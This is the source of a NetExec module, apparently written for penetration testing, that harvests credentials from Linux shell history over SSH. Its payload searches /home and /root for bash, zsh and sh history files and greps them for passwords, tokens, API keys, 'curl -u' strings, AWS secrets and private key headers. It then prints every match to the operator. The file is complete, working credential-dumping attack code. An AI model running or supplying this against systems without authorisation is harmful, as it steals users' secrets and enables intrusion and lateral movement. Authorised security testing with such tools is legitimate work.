from nxc.helpers.misc import CATEGORY


class NXCModule:
    """
    Grep shell history files for credential-related lines on Linux.

    Module by meisterlos
    """

    name = "shell-history-creds"
    description = (
        "Search bash/zsh history for passwords, tokens, and common secret patterns."
    )
    supported_protocols = ["ssh"]
    category = CATEGORY.CREDENTIAL_DUMPING

    def __init__(self):
        self.search_path = "/home /root"
        self.keywords = (
            "password passw secret token api_key apikey credential "
            "curl -u aws_secret access_key BEGIN PRIVATE"
        )

    def options(self, context, module_options):
        r"""
        SEARCH_PATH    find roots (default: "/home /root")
        KEYWORDS       Space-separated grep terms (default: built-in list)
        """
        if "SEARCH_PATH" in module_options:
            self.search_path = module_options["SEARCH_PATH"]
        if "KEYWORDS" in module_options:
            self.keywords = module_options["KEYWORDS"]

    def on_login(self, context, connection):
        if getattr(connection, "server_os_platform", "") != "Linux":
            context.log.display("Target is not Linux; skipping shell-history-creds")
            return

        grep_pattern = self.keywords.replace(" ", "|")
        payload = (
            f"find {self.search_path} -maxdepth 5 -type f \\( "
            "-name '.bash_history' -o -name '.zsh_history' -o -name '.sh_history' -o -name 'history' "
            "\\) -readable 2>/dev/null | while IFS= read -r f; do "
            f'grep -Ein \'{grep_pattern}\' "$f" 2>/dev/null | sed "s|^|$f:|"; done'
        )
        output = connection.execute(f'/bin/bash -c "{payload}"')
        if not output:
            context.log.fail("No sensitive history lines matched")
            return

        context.log.success("History lines matching credential patterns:")
        for line in output.splitlines():
            if line.strip():
                context.log.highlight(line.rstrip()[:500])
